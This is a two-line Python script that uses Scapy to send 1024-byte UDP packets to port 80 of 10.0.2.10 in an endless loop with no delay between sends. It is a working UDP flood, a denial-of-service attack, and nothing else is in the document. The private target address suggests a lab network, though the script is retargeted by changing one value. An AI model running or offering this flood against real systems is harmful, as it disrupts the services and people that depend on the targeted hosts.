from scapy.all import IP, UDP, Raw, send
send(IP(dst="10.0.2.10")/UDP(dport=80)/Raw(load=b"x"*1024), loop=1, inter=0)